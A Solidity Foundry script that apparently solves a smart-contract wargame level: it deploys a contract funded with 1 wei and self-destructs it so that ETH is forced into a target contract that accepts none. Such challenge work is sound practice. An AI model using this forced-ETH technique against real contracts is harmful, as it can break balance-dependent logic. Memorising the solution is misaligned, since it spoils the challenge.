// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {BaseLevelScript} from "./BaseLevel.s.sol";
import "forge-std/Script.sol";
import "forge-std/console2.sol";

// TODO: Define the target contract interface
interface ITarget {
    // Add interface methods here
}

contract SelfDestructable {
    // Constructor to receive ETH when deployed
    constructor() payable {}
    
    function destroy(address payable _addr) public {
        selfdestruct(_addr);
    }
}

contract LevelScript is BaseLevelScript {
    function run() external {
        setUpBase();

        console2.log("Target contract:", INSTANCE);
        console2.log("Initial target balance:", INSTANCE.balance);

        // Deploy the self-destruct contract with some ETH
        SelfDestructable sd = new SelfDestructable{value: 1 wei}();
        console2.log("SelfDestructable deployed at:", address(sd));
        console2.log("SelfDestructable balance:", address(sd).balance);
        
        // Destroy it and force send ETH to target
        sd.destroy(payable(INSTANCE));
        
        console2.log("After selfdestruct:");
        console2.log("Target balance:", INSTANCE.balance);

        tearDownBase();
    }
}



